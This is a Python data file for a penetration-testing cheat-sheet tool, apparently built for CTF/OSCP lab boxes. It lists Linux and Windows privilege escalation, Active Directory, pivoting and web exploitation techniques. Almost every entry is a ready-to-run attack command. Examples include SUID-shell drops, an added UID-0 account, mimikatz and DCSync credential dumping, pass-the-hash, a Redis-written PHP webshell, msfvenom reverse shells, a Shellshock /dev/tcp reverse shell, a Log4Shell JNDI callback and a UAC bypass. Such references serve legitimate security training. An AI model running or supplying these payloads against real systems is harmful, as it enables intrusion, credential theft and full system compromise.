    t("Linux Privesc", "Writable cron / PATH hijack", ["cron", "path-hijack", "privesc", "linux", "writable"],
      "cat /etc/crontab ; ls -la /etc/cron.*\n"
      "# root cron runs 'backup' with no absolute path and . in PATH:\n"
      "echo -e '#!/bin/bash\\ncp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash' > backup\n"
      "chmod +x backup",
      [("/etc/crontab", "scheduled jobs + the PATH they use"),
       ("no absolute path", "if cron calls 'backup' not '/usr/bin/backup', you win the name race"),
       ("chmod +s", "make a root-owned SUID bash: /tmp/rootbash -p gives root")],
      "A root job that runs a world-writable script, or resolves a command via a PATH you control, is a reliable root. The SUID-bash drop is the classic payload."),

    t("Linux Privesc", "Writable /etc/passwd", ["etc-passwd", "privesc", "linux", "writable", "root"],
      "openssl passwd -1 -salt x pass123\n"
      "echo 'hacker:$1$x$<hash>:0:0:root:/root:/bin/bash' >> /etc/passwd\n"
      "su hacker   # password: pass123",
      [("openssl passwd -1", "make an MD5-crypt hash for the new account"),
       ("...:0:0:...", "UID 0 and GID 0 = root"),
       ("su hacker", "switch to your new root-equivalent user")],
      "If /etc/passwd is writable you don't need to crack anything - add your own UID-0 user. Rare but instant."),

    t("Linux Privesc", "NFS no_root_squash root", ["nfs", "no-root-squash", "privesc", "suid", "linux"],
      "# target /etc/exports shows:  /share *(rw,no_root_squash)\n"
      "# on YOUR box (as root):\n"
      "mount -t nfs $IP:/share /mnt; cp /bin/bash /mnt/sh; chmod +s /mnt/sh\n"
      "# on target:  /share/sh -p",
      [("no_root_squash", "your remote root is treated as root on the share"),
       ("chmod +s as root", "create a root-owned SUID binary on the share"),
       ("/share/sh -p", "run it on the target - -p keeps the SUID privileges")],
      "When an export trusts remote root, you forge a SUID root binary from your own machine and execute it on the target. Bridges the Enumeration NFS finding to root."),

    t("Linux Privesc", "Kernel / sudo version exploits", ["kernel-exploit", "pwnkit", "dirtypipe", "sudo", "privesc", "cve"],
      "uname -a ; cat /etc/os-release\n"
      "sudo --version\n"
      "searchsploit linux kernel <version>",
      [("uname -a", "kernel version -> searchsploit"),
       ("sudo --version", "vuln to Baron Samedit CVE-2021-3156 if < 1.9.5p2"),
       ("notable", "PwnKit CVE-2021-4034 (pkexec), DirtyPipe 5.8-5.16.11")],
      "Last resort when config-based routes dry up, because kernel exploits can panic the box. PwnKit and Baron Samedit are near-universal on older images and very stable."),

    t("Linux Privesc", "Docker / lxd group escape", ["docker", "lxd", "group", "privesc", "linux", "container"],
      "id   # you're in 'docker' or 'lxd'\n"
      "docker run -v /:/mnt --rm -it alpine chroot /mnt sh",
      [("-v /:/mnt", "mount the host's root filesystem into the container"),
       ("chroot /mnt sh", "break into the host FS as root (container runs as root)")],
      "Membership of docker/lxd is root-equivalent by design - you mount the host disk and chroot in. Check 'id' on every foothold for these groups.")
]

# ---------------------------------------------------------------------------
# WINDOWS PRIVESC
# ---------------------------------------------------------------------------
TECHNIQUES += [
    t("Windows Privesc", "Check your privileges and token", ["whoami", "privesc", "windows", "token", "seimpersonate"],
      "whoami /priv\n"
      "whoami /all\n"
      "whoami /groups",
      [("/priv", "enabled privileges - SeImpersonate/SeBackup/SeRestore are gold"),
       ("/all", "groups + privileges + token in one view"),
       ("/groups", "group memberships (look for high-value SIDs)")],
      "Decides your route in one line. SeImpersonate -> Potato to SYSTEM; SeBackup/SeRestore -> read SAM; admin group -> UAC bypass."),

    t("Windows Privesc", "SeImpersonate to SYSTEM (Potato)", ["seimpersonate", "potato", "printspoofer", "godpotato", "privesc", "windows"],
      "PrintSpoofer64.exe -i -c cmd\n"
      "GodPotato -cmd \"cmd /c whoami\"",
      [("SeImpersonate", "the privilege these abuse (default on service accounts/IIS)"),
       ("PrintSpoofer -i -c cmd", "interactive SYSTEM cmd via the print spooler"),
       ("GodPotato", "works across modern Windows where JuicyPotato doesn't")],
      "Service accounts (IIS, MSSQL) almost always hold SeImpersonate. A Potato turns that into SYSTEM in seconds - the standard web-shell-to-SYSTEM jump on Windows."),

    t("Windows Privesc", "Automated enum: winPEAS / PowerUp / Seatbelt", ["winpeas", "powerup", "seatbelt", "privesc", "windows", "enumeration"],
      "winPEASx64.exe\n"
      "powershell -ep bypass -c \"Import-Module .\\PowerUp.ps1; Invoke-AllChecks\"",
      [("winPEAS", "catch-all: services, creds, patches, tokens"),
       ("PowerUp Invoke-AllChecks", "finds service/permission misconfigs and suggests the exploit"),
       ("-ep bypass", "skip the execution policy (it's not a security boundary)")],
      "Run one, read top to bottom. PowerUp is great because it names the exact abuse function to run next (e.g. Install-ServiceAbuse)."),

    t("Windows Privesc", "Service misconfigs (unquoted path / weak perms)", ["service", "unquoted-path", "privesc", "windows", "accesschk"],
      "wmic service get name,pathname,startmode | findstr /i \"auto\" | findstr /iv \"C:\\Windows\"\n"
      "accesschk.exe -uwcqv user *\n"
      "sc config <svc> binpath= \"C:\\Temp\\s.exe\" & sc start <svc>",
      [("unquoted path with spaces", "Windows tries C:\\Program.exe first - drop yours there"),
       ("accesschk -uwcqv", "find services your user can modify/start"),
       ("sc config binpath=", "repoint the service at your binary, then start it")],
      "If you can modify a service that runs as SYSTEM, you own SYSTEM. Unquoted paths and weak service ACLs are the two most common findings."),

    t("Windows Privesc", "Hunt stored credentials", ["credentials", "privesc", "windows", "gpp", "unattend", "registry"],
      "cmdkey /list\n"
      "reg query HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Winlogon\n"
      "findstr /si password *.xml *.ini *.txt *.config",
      [("cmdkey /list", "saved creds you can reuse with 'runas /savecred'"),
       ("Winlogon", "DefaultUserName/DefaultPassword for autologon"),
       ("findstr /si password", "recursively grep config files for passwords"),
       ("unattend.xml / Groups.xml", "deployment + GPP cPassword - decryptable with gpp-decrypt")],
      "Windows hides passwords everywhere: autologon registry keys, unattended-install files, GPP XML on SYSVOL, saved RDP creds. One find usually unlocks a higher-priv account."),

    t("Windows Privesc", "Dump secrets with mimikatz", ["mimikatz", "credentials", "windows", "lsass", "pass-the-hash", "privesc"],
      "privilege::debug\n"
      "sekurlsa::logonpasswords\n"
      "lsadump::sam",
      [("privilege::debug", "acquire SeDebug so you can read LSASS"),
       ("sekurlsa::logonpasswords", "pull plaintext/NTLM of logged-on users from memory"),
       ("lsadump::sam", "dump local account hashes from the SAM")],
      "Once you're admin/SYSTEM, mimikatz harvests the credentials of everyone who's logged in - which is how you move from one Windows box to the next.")
]

# ---------------------------------------------------------------------------
# ACTIVE DIRECTORY
# ---------------------------------------------------------------------------
TECHNIQUES += [
    t("Active Directory", "Map the domain with BloodHound", ["bloodhound", "sharphound", "active-directory", "enumeration", "attack-path"],
      "bloodhound-python -u user -p pass -d box.htb -ns $IP -c All\n"
      "# or on-host: SharpHound.exe -c All",
      [("-c All", "collect sessions, ACLs, group memberships, trusts"),
       ("bloodhound-python", "remote collector from Kali - no code on the target"),
       ("-ns", "the domain's DNS server (the DC)")],
      "Ingest the data into the BloodHound GUI and run 'Shortest paths to Domain Admins'. It turns a pile of ACLs into a clickable attack path - the backbone of AD work."),

    t("Active Directory", "Kerberoasting", ["kerberoast", "active-directory", "spn", "hashcat", "credentials"],
      "GetUserSPNs.py box.htb/user:pass -dc-ip $IP -request\n"
      "hashcat -m 13100 spn.hash rockyou.txt",
      [("GetUserSPNs -request", "ask the DC for TGS tickets of every service account"),
       ("-m 13100", "hashcat mode for the Kerberos TGS hash"),
       ("SPN", "service accounts' tickets are encrypted with their password hash")],
      "Any domain user can request service tickets, which are encrypted with the service account's password - crack offline, no lockout risk. Service accounts often have weak, static passwords and high privilege."),

    t("Active Directory", "AS-REP roasting", ["asreproast", "active-directory", "kerberos", "hashcat", "credentials"],
      "GetNPUsers.py box.htb/ -usersfile users.txt -no-pass -dc-ip $IP\n"
      "hashcat -m 18200 asrep.hash rockyou.txt",
      [("-no-pass", "no creds needed - target accounts with pre-auth disabled"),
       ("-usersfile", "list of users to test"),
       ("-m 18200", "hashcat mode for the AS-REP hash")],
      "Accounts with 'Do not require Kerberos pre-auth' leak a crackable hash to anyone, unauthenticated. Pure win if you have even a username list."),

    t("Active Directory", "Pass-the-Hash", ["pass-the-hash", "ntlm", "active-directory", "lateral-movement", "evil-winrm", "nxc"],
      "nxc smb $IP -u Administrator -H <NTLM> --local-auth\n"
      "evil-winrm -i $IP -u Administrator -H <NTLM>\n"
      "psexec.py -hashes :<NTLM> Administrator@$IP",
      [("-H <NTLM>", "authenticate with the hash - no plaintext needed"),
       ("evil-winrm", "interactive PowerShell over WinRM (5985)"),
       ("psexec.py -hashes", "SYSTEM shell over SMB using the hash")],
      "NTLM auth never needs the plaintext - the hash IS the credential. Dump a hash on one box, spray it across the domain. The core AD lateral move."),

    t("Active Directory", "DCSync (dump the domain)", ["dcsync", "secretsdump", "active-directory", "krbtgt", "ntds", "credentials"],
      "secretsdump.py box.htb/user:pass@$IP\n"
      "secretsdump.py -just-dc-ntlm box.htb/user:pass@$IP",
      [("secretsdump", "replicate password hashes from the DC"),
       ("-just-dc-ntlm", "only the domain NTLM hashes (incl. krbtgt and Administrator)"),
       ("needs", "Replication rights - Domain Admin, or an ACL that grants DS-Replication")],
      "The endgame: pull every hash in the domain, including krbtgt (Golden Ticket) and the domain Administrator. BloodHound shows you which account can do it."),

    t("Active Directory", "LLMNR poisoning with Responder", ["responder", "llmnr", "netntlm", "active-directory", "ntlmrelayx", "mitm"],
      "sudo responder -I tun0 -wv\n"
      "# crack what you catch:\n"
      "hashcat -m 5600 netntlmv2.hash rockyou.txt",
      [("-I tun0", "listen on the VPN/LAN interface"),
       ("-wv", "run the rogue WPAD + servers, verbose"),
       ("-m 5600", "hashcat mode for NetNTLMv2")],
      "Windows broadcasts name lookups (LLMNR/NBT-NS); Responder answers and captures the NetNTLMv2 auth. Crack it, or relay it with ntlmrelayx to a host where SMB signing is off.")
]

# ---------------------------------------------------------------------------
# PIVOTING & TUNNELING
# ---------------------------------------------------------------------------
TECHNIQUES += [
    t("Pivoting and Tunneling", "SSH port forwarding (L / R / D)", ["ssh", "port-forward", "pivoting", "tunnel", "proxychains"],
      "ssh -L 8080:127.0.0.1:80 user@$IP     # local: reach target's internal :80 at your :8080\n"
      "ssh -R 9001:127.0.0.1:9001 user@$IP   # remote: expose YOUR service to the target\n"
      "ssh -D 1080 user@$IP                  # dynamic: a SOCKS proxy over SSH",
      [("-L local:host:port", "forward a local port to a host reachable FROM the server"),
       ("-R remote:host:port", "forward a port on the server back to you"),
       ("-D 1080", "SOCKS proxy - send any tool through the pivot via proxychains")],
      "When a foothold can reach a second network you can't, SSH tunnels bridge it with zero extra tooling. -D + proxychains is the most flexible: run nmap/ffuf against the inner net."),

    t("Pivoting and Tunneling", "proxychains + SOCKS", ["proxychains", "socks", "pivoting", "tunnel", "nmap"],
      "# /etc/proxychains4.conf  ->  socks5 127.0.0.1 1080\n"
      "proxychains -q nmap -sT -Pn -p 445,3389 172.16.0.5\n"
      "proxychains -q evil-winrm -i 172.16.0.5 -u user -p pass",
      [("socks5 127.0.0.1 1080", "point proxychains at your tunnel's SOCKS port"),
       ("-sT -Pn", "TCP connect + no ping - the only scan types that survive a proxy"),
       ("-q", "quiet proxychains' per-connection chatter")],
      "The glue that sends ordinary tools through a pivot. Remember: only full TCP-connect works through SOCKS, so no -sS, no UDP, and no ICMP host discovery."),

    t("Pivoting and Tunneling", "chisel reverse SOCKS", ["chisel", "pivoting", "socks", "tunnel", "reverse"],
      "# you (server):\n"
      "./chisel server -p 8000 --reverse\n"
      "# target (client):\n"
      "./chisel client 10.10.14.x:8000 R:socks",
      [("server --reverse", "accept reverse tunnels back to you"),
       ("client ... R:socks", "the target dials out and gives you a SOCKS proxy on :1080"),
       ("reverse", "the target connects to YOU - survives inbound firewalls")],
      "When you can't SSH into the pivot (Windows, no creds), chisel builds the SOCKS tunnel over a single outbound HTTP connection. Pair with proxychains exactly like SSH -D."),

    t("Pivoting and Tunneling", "ligolo-ng (tun-based pivot)", ["ligolo", "pivoting", "tunnel", "tun", "socks"],
      "# you:\n"
      "sudo ip tuntap add user $USER mode tun ligolo; sudo ip link set ligolo up\n"
      "./proxy -selfcert\n"
      "# target:\n"
      "./agent -connect 10.10.14.x:11601 -ignore-cert",
      [("ip tuntap ... ligolo", "create a tun interface for the remote network"),
       ("proxy -selfcert", "your listener with a throwaway TLS cert"),
       ("agent -connect", "the target connects back; add its subnet as a route")],
      "The modern favourite: no proxychains, no SOCKS quirks. After adding a route to the target's subnet, every tool reaches the inner network natively - nmap -sS and all."),

    t("Pivoting and Tunneling", "Windows netsh port forward", ["netsh", "port-forward", "windows", "pivoting", "portproxy"],
      "netsh interface portproxy add v4tov4 listenport=3389 listenaddress=0.0.0.0 connectport=3389 connectaddress=172.16.0.5",
      [("portproxy add v4tov4", "forward an IPv4 port to another IPv4 host"),
       ("listenport/listenaddress", "what to open on the compromised Windows box"),
       ("connectport/connectaddress", "the internal host:port to reach")],
      "A native Windows pivot when you can't drop chisel/ligolo. Opens a forwarder on the compromised host so you reach a deeper box through it (don't forget the firewall rule).")
]

# ---------------------------------------------------------------------------
# EXTRAS (common footholds that fill real gaps)
# ---------------------------------------------------------------------------
TECHNIQUES += [
    t("Enumeration", "MSSQL foothold & xp_cmdshell", ["mssql", "mssqlclient", "xp-cmdshell", "database", "rce", "impacket"],
      "mssqlclient.py box.htb/user:pass@$IP -windows-auth\n"
      "SQL> EXEC sp_configure 'show advanced options',1; RECONFIGURE;\n"
      "SQL> EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE;\n"
      "SQL> EXEC xp_cmdshell 'whoami';",
      [("mssqlclient.py -windows-auth", "log into MSSQL (1433) with domain/local creds"),
       ("sp_configure 'xp_cmdshell',1", "re-enable the command-exec stored procedure"),
       ("EXEC xp_cmdshell 'cmd'", "run OS commands as the SQL service account")],
      "MSSQL service accounts usually hold SeImpersonate, so xp_cmdshell RCE feeds straight into a Potato to SYSTEM. Also try 'enable_xp_cmdshell' in nxc's mssql module."),

    t("Access and Shells", "WinRM shell with evil-winrm", ["evil-winrm", "winrm", "windows", "shell", "5985", "lateral-movement"],
      "evil-winrm -i $IP -u user -p pass\n"
      "evil-winrm -i $IP -u user -H <NTLM>\n"
      "*Evil-WinRM* PS> upload linpeas.exe   ;   download loot.txt",
      [("-i / -u / -p", "target / user / password"),
       ("-H <NTLM>", "pass-the-hash instead of a password"),
       ("upload / download", "built-in file transfer over the WinRM channel")],
      "The clean way onto a Windows box when the user is in Remote Management Users (port 5985). Full PowerShell with upload/download baked in - no shell-stabilising needed."),

    t("Access and Shells", "RDP from Kali with xfreerdp", ["rdp", "xfreerdp", "windows", "3389", "pass-the-hash", "gui"],
      "xfreerdp /u:user /p:pass /v:$IP /dynamic-resolution +clipboard /drive:share,.\n"
      "xfreerdp /u:Administrator /pth:<NTLM> /v:$IP",
      [("/u /p /v", "user / password / target"),
       ("/pth:<NTLM>", "pass-the-hash over RDP (if Restricted Admin is on)"),
       ("+clipboard", "share the clipboard - paste commands straight in"),
       ("/drive:share,.", "mount your current dir as a drive inside the session")],
      "A GUI session is sometimes the only way to reach a local-only app or finish a privesc that needs a desktop. The mounted drive is the fastest way to move tools in and loot out.")
]

# ===========================================================================
# EXTENSION PACK
# ===========================================================================

# --- more Enumeration -------------------------------------------------------
TECHNIQUES += [
    t("Enumeration", "SMTP username enumeration", ["smtp", "smtp-user-enum", "email", "users", "enumeration", "port-25"],
      "smtp-user-enum -M VRFY -U users.txt -t $IP\n"
      "smtp-user-enum -M RCPT -U users.txt -t $IP",
      [("-M VRFY", "ask the mail server to verify a mailbox exists"),
       ("-M RCPT", "fallback method when VRFY is disabled"),
       ("-U / -t", "username list / target")],
      "Port 25 will often confirm which usernames are real before you spray them anywhere else. Valid names feed AS-REP roasting and SSH/SMB spraying."),

    t("Enumeration", "Kerberos user enumeration (kerbrute)", ["kerbrute", "kerberos", "active-directory", "users", "enumeration", "stealth"],
      "kerbrute userenum -d box.htb --dc $IP users.txt",
      [("userenum", "validate usernames via Kerberos pre-auth responses"),
       ("-d / --dc", "domain / domain controller"),
       ("(stealth)", "a bad username and a bad password look different to the KDC")],
      "The quiet way to find valid AD accounts: pure username enumeration doesn't log a failed logon and doesn't touch lockout counters. Confirmed users then go to AS-REP roasting or a careful spray.",
      "userenum is safe for lockout; 'kerbrute passwordspray' is NOT - that one tries a password and counts against lockout."),

    t("Enumeration", "Unauthenticated Redis", ["redis", "redis-cli", "nosql", "rce", "enumeration", "port-6379"],
      "redis-cli -h $IP\n"
      "$IP:6379> info\n"
      "$IP:6379> config set dir /var/www/html\n"
      "$IP:6379> config set dbfilename shell.php\n"
      "$IP:6379> set x '<?php system($_GET[\"c\"]); ?>'\n"
      "$IP:6379> save",
      [("info", "version + whether it's a replica/master (and if auth is off)"),
       ("config set dir / dbfilename", "point Redis' save path at a web root"),
       ("save", "writes the key contents to that file - now a webshell")],
      "Redis on 6379 with no password lets you write arbitrary files: a webshell into a web root, or an SSH key into ~/.ssh/authorized_keys. One of the cleanest unauth-to-RCE chains."),

    t("Enumeration", "rsync module enumeration", ["rsync", "file-transfer", "enumeration", "port-873", "anonymous"],
      "rsync -av --list-only rsync://$IP/\n"
      "rsync -av rsync://$IP/share/ ./loot/",
      [("--list-only", "list the exposed modules without downloading"),
       ("rsync://$IP/share/", "pull (or push) a module's contents"),
       ("port 873", "rsync daemon - frequently anonymous")],
      "Exposed rsync modules leak files and sometimes allow writing - drop a cron or an authorized_keys where it syncs. Always list first, then pull anything readable for offline grep."),

    t("Enumeration", "DNS subdomain brute-force", ["dns", "gobuster", "subdomain", "enumeration", "bruteforce"],
      "gobuster dns -d box.htb -r $IP -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt",
      [("dns", "brute-force real DNS records, not vhosts"),
       ("-d", "the parent domain"),
       ("-r $IP", "use the box's DNS server as the resolver")],
      "When a zone transfer is refused, brute the names instead. Different from vhost fuzzing: this resolves actual DNS records (and can reveal internal hosts the DNS server knows about).")
]

# --- Web Exploitation class -------------------------------------------------
TECHNIQUES += [
    t("Web Exploitation", "Server-Side Request Forgery (SSRF)", ["ssrf", "web", "cloud", "metadata", "internal", "gopher"],
      "http://$IP/fetch?url=http://127.0.0.1:8080/admin\n"
      "http://$IP/fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/",
      [("url=http://127.0.0.1:...", "make the server hit its own internal-only services"),
       ("169.254.169.254", "the cloud metadata endpoint - leaks IAM creds on AWS"),
       ("gopher://", "smuggle raw bytes to talk to Redis/MySQL/SMTP internally")],
      "Turn the server into your proxy to reach things you can't: internal admin panels, cloud metadata, and port scans of the internal network.",
      "Filter blocking 'localhost'/'127.0.0.1'? Try 127.1, 0177.0.0.1, 2130706433 (decimal), or [::1]."),

    t("Web Exploitation", "XML External Entity (XXE)", ["xxe", "web", "xml", "file-read", "ssrf", "svg"],
      '<?xml version="1.0"?>\n'
      '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>\n'
      "<root><name>&xxe;</name></root>\n"
      "# source read:  php://filter/convert.base64-encode/resource=index.php",
      [("<!ENTITY xxe SYSTEM \"file://...\">", "define an entity that points at a local file"),
       ("&xxe;", "reference it so the parser inlines the file into the response"),
       ("php://filter", "base64-wrap source so XML-breaking chars survive")],
      "Any XML sink - SOAP APIs, file uploads that parse .docx/.svg/.xml - can be coerced into reading local files or making SSRF requests. Confirm with /etc/passwd."),

    t("Web Exploitation", "Insecure deserialization", ["deserialization", "web", "ysoserial", "java", "php", "rce"],
      "java -jar ysoserial.jar CommonsCollections5 'bash -c {echo,BASE64}|{base64,-d}|bash' | base64 -w0\n"
      "# PHP: craft an O:<len>:\"Class\":... gadget hitting __wakeup/__destruct",
      [("ysoserial <gadget>", "build a serialized object that runs code when deserialized"),
       ("CommonsCollections5", "a common Java gadget chain - try several"),
       ("base64 blob", "paste into the cookie/param/ViewState that the app deserializes")],
      "Apps that unserialize user data (Java ViewState/JSF, PHP objects, .NET) run your gadget on load.",
      "Tell-tale signs: a Java serialized blob base64-decodes to bytes starting 'rO0AB'; .NET ViewState starts with a long base64 beginning with '/w' or 'AAEA'."),

    t("Web Exploitation", "IDOR / broken access control", ["idor", "access-control", "web", "authorization", "privilege-escalation"],
      "GET /api/user/1   ->   GET /api/user/2\n"
      "POST /update {\"role\":\"user\"}   ->   {\"role\":\"admin\"}\n"
      "forced browse:  /admin  /api/admin  /user/2/invoice",
      [("swap the id", "access another object you shouldn't (horizontal)"),
       ("change the role/flag", "grant yourself more rights (vertical)"),
       ("forced browsing", "hit privileged endpoints directly - no link needed")],
      "No server-side ownership check means the ID in the request is the only thing guarding the data. Increment it, tamper roles, and brute hidden endpoints."),

    t("Web Exploitation", "Tomcat manager WAR deploy", ["tomcat", "war", "jsp", "web", "rce", "default-creds"],
      "msfvenom -p java/jsp_shell_reverse_tcp LHOST=10.10.14.x LPORT=443 -f war -o s.war\n"
      'curl --upload-file s.war "http://tomcat:s3cret@$IP:8080/manager/text/deploy?path=/s"\n'
      "curl http://$IP:8080/s/   # triggers the shell",
      [("/manager/text/deploy", "the authenticated deploy endpoint"),
       ("-f war", "package the JSP shell as a deployable web app"),
       ("tomcat:s3cret", "try default creds: tomcat/tomcat, admin/admin, tomcat/s3cret")],
      "Authenticated Tomcat manager = RCE: deploy a JSP webshell as a WAR, then browse to it. Brute /manager/html with the default credential list first."),

    t("Web Exploitation", "Jenkins Groovy script console", ["jenkins", "groovy", "web", "rce", "ci"],
      "// at /script :\n"
      'String host="10.10.14.x";int port=443;String cmd="/bin/bash";'
      "Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start();"
      "Socket s=new Socket(host,port); /* wire streams */",
      [("/script", "Jenkins' Groovy console - runs code as the Jenkins user"),
       ("ProcessBuilder", "spawn a process = OS command execution"),
       ("(auth)", "often weak/default creds, sometimes anonymous")],
      "Reaching /script is instant RCE. Even without it, the build-step configuration lets you run shell commands. Jenkins usually runs as a privileged service account."),

    t("Web Exploitation", "Werkzeug / Flask debug console", ["werkzeug", "flask", "python", "web", "rce", "debug"],
      "http://$IP/console   (if debug=True)\n"
      "# or trigger an error to get the interactive traceback + PIN prompt",
      [("/console", "Werkzeug's interactive Python shell when debug mode is on"),
       ("PIN", "derivable from machine details leaked in tracebacks"),
       ("debug=True", "the misconfiguration - never meant for production")],
      "A Flask app left in debug mode exposes a Python console = RCE. If it's PIN-locked, the PIN is computable from information the traceback itself leaks (username, machine-id, module path)."),

    t("Web Exploitation", "Exposed .git directory dump", ["git", "git-dumper", "web", "source-disclosure", "secrets"],
      "git-dumper http://$IP/.git/ ./loot\n"
      "cd loot && git log -p | grep -iE 'pass|secret|key|token'",
      [("git-dumper", "reconstruct the repo from an exposed .git/ folder"),
       ("git log -p", "read the full history - deleted secrets still live in old commits"),
       ("grep", "sweep for credentials and keys")],
      "Developers deploy the .git folder by accident constantly. Dumping it gives you the full source (find the logic/vulns) and often credentials buried in the commit history.")
]

# --- named CVE chains -------------------------------------------------------
TECHNIQUES += [
    t("Access and Shells", "EternalBlue (MS17-010)", ["eternalblue", "ms17-010", "smb", "windows", "rce", "cve"],
      "nmap -p445 --script smb-vuln-ms17-010 $IP\n"
      "# manual (no Metasploit): AutoBlue-MS17-010\n"
      "python3 eternalblue_exploit7.py $IP shellcode/sc_x64.bin",
      [("smb-vuln-ms17-010", "the NSE check that confirms the box is vulnerable"),
       ("AutoBlue", "a scripted manual exploit - keeps your Metasploit allowance free"),
       ("shellcode", "generate it with the repo's shell_prep.sh to call back to you")],
      "SMBv1 RCE to SYSTEM on Win7/2008-era hosts. Confirm with the NSE script first; use the Python exploit so you don't spend your one-and-only Metasploit box on it.",
      "The MSF module is more reliable but costs your single Metasploit use - weigh it against saving MSF for a harder target."),

    t("Web Exploitation", "Shellshock (CVE-2014-6271)", ["shellshock", "cgi", "bash", "web", "rce", "cve"],
      'curl -H "User-Agent: () { :;}; echo; /bin/bash -i >& /dev/tcp/10.10.14.x/443 0>&1" http://$IP/cgi-bin/status',
      [("() { :;};", "a bash function definition - the trigger"),
       ("; <command>", "bash runs whatever trails the definition"),
       ("/cgi-bin/", "look here: CGI scripts pass headers into bash's environment")],
      "Any CGI that shells out runs your payload because vulnerable bash executes code trailing a function definition in an environment variable. Smuggle it in User-Agent, Cookie or Referer."),

    t("Web Exploitation", "Log4Shell (CVE-2021-44228)", ["log4shell", "log4j", "jndi", "java", "web", "rce", "cve"],
      "# inject into any logged field (header, username, search):\n"
      "${jndi:ldap://10.10.14.x:1389/a}\n"
      "# serve the payload: JNDIExploit / rogue-jndi on :1389",
      [("${jndi:ldap://...}", "makes vulnerable Log4j do a JNDI lookup"),
       ("JNDI server", "responds with a reference to a remote Java class"),
       ("(result)", "the app downloads and executes that class = RCE")],
      "If a Java app logs attacker-controlled input, this string turns a log line into code execution. Try it in User-Agent, X-Forwarded-For and any form field; watch your JNDI server for the hit.")
]
# --- more Linux Privesc -----------------------------------------------------
TECHNIQUES += [
    t("Linux Privesc", "Wildcard injection (tar / chown in cron)", ["wildcard", "tar", "cron", "privesc", "linux", "argument-injection"],
      "# a root cron runs:  tar czf /backup/b.tgz *   in a dir you can write to\n"
      "echo 'cp /bin/bash /tmp/rb; chmod +s /tmp/rb' > x.sh\n"
      "echo '' > '--checkpoint=1'\n"
      "echo '' > '--checkpoint-action=exec=sh x.sh'",
      [("*", "the shell expands it to every filename, including ones that look like flags"),
       ("--checkpoint-action=exec=", "a real tar option - run a command mid-archive"),
       ("files named like options", "tar reads them as arguments, not data")],
      "When a root job runs tar/chown/rsync with a wildcard in a directory you control, plant files whose names are command-line options. The tool executes your script as root.",
      "Same trick works with rsync (-e), chown (--reference) and other tools that take option-style arguments."),

    t("Linux Privesc", "LD_PRELOAD / LD_LIBRARY_PATH via sudo", ["ld-preload", "sudo", "privesc", "linux", "shared-library", "env-keep"],
      "# sudo -l shows:  env_keep+=LD_PRELOAD\n"
      "gcc -fPIC -shared -o /tmp/x.so x.c -nostartfiles   # x.c defines _init() -> setuid(0);system(\"/bin/bash\")\n"
      "sudo LD_PRELOAD=/tmp/x.so <any-allowed-command>",
      [("env_keep+=LD_PRELOAD", "sudo preserves your LD_PRELOAD into the root process"),
       ("_init()", "runs as the library loads, before the real program - as root"),
       ("LD_PRELOAD=/tmp/x.so", "force your library into the sudo'd binary")],
      "If a sudo rule keeps LD_PRELOAD (or LD_LIBRARY_PATH), your shared object loads into the root process and its constructor gives you a root shell - no matter which command is allowed."),

    t("Linux Privesc", "Writable systemd service / timer", ["systemd", "service", "timer", "privesc", "linux", "writable"],
      "find /etc/systemd/system -writable 2>/dev/null\n"
      "# edit ExecStart= to your payload, then:\n"
      "systemctl daemon-reload && sudo systemctl restart vuln.service",
      [("/etc/systemd/system", "unit files - services run as root unless told otherwise"),
       ("ExecStart=", "the binary/script a unit runs; writable = root"),
       ("daemon-reload", "make systemd pick up your edit")],
      "The modern cron. A writable unit file - or a writable binary that a root unit calls - is root. Check both the .service files and the paths inside their ExecStart."),

    t("Linux Privesc", "screen / tmux session hijack", ["screen", "tmux", "privesc", "linux", "session-hijack"],
      "screen -ls                # look for a root-owned session\n"
      "screen -x root/<id>        # attach to it\n"
      "ls -la /tmp /var/tmp | grep -i tmux ; tmux -S <socket> attach",
      [("screen -x", "attach to a shared session you don't own"),
       ("-S <socket>", "tmux: point at another user's socket file"),
       ("world-accessible socket", "the misconfig - a root session left attachable")],
      "Admins leave detached root screen/tmux sessions with loose socket permissions. Attach and you're in a live root shell - no exploit, no password."),

    t("Linux Privesc", "Python library / module hijack", ["python", "library-hijack", "privesc", "linux", "pythonpath", "sudo"],
      "# a root script does:  import config   (and runs from a dir you can write)\n"
      "echo 'import os; os.setuid(0); os.system(\"/bin/bash\")' > config.py",
      [("import <module>", "Python searches the script's own directory first"),
       ("writable dir / PYTHONPATH", "drop your module earlier in the search path"),
       ("os.setuid(0)", "your code runs as root when the script imports it")],
      "If root runs a Python script that imports a module from a path you can write to (its own folder, or a PYTHONPATH sudo keeps), your look-alike module executes as root. Pairs with a sudo-runnable script."),
]

# --- more Windows Privesc ---------------------------------------------------
TECHNIQUES += [
    t("Windows Privesc", "AlwaysInstallElevated", ["alwaysinstallelevated", "msi", "privesc", "windows", "registry"],
      'reg query HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\Installer /v AlwaysInstallElevated\n'
      'reg query HKCU\\SOFTWARE\\Policies\\Microsoft\\Windows\\Installer /v AlwaysInstallElevated\n'
      "msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.10.14.x LPORT=443 -f msi -o x.msi\n"
      "msiexec /quiet /qn /i x.msi",
      [("both keys = 0x1", "any .msi installs with SYSTEM privileges"),
       ("-f msi", "build the payload as an installer package"),
       ("msiexec /quiet /i", "install it silently -> SYSTEM")],
      "When both the HKLM and HKCU keys are set to 1, any user can install an MSI as SYSTEM. winPEAS flags it; it's one of the fastest Windows wins."),

    t("Windows Privesc", "UAC bypass (fodhelper)", ["uac", "fodhelper", "bypass", "windows", "privesc", "registry"],
      'reg add "HKCU\\Software\\Classes\\ms-settings\\Shell\\Open\\command" /d "cmd /c start C:\\Temp\\s.exe" /f\n'
      'reg add "HKCU\\Software\\Classes\\ms-settings\\Shell\\Open\\command" /v DelegateExecute /f\n'
      "start fodhelper.exe",
      [("ms-settings\\Shell\\Open\\command", "fodhelper reads this key when it auto-elevates"),
       ("DelegateExecute (empty)", "forces it to use your command value"),
       ("fodhelper.exe", "an auto-elevating trusted binary - runs your cmd high-integrity")],
      "You're in the admin group but stuck at medium integrity (a UAC-limited shell). fodhelper auto-elevates and executes your registry command, handing you a high-integrity shell."),

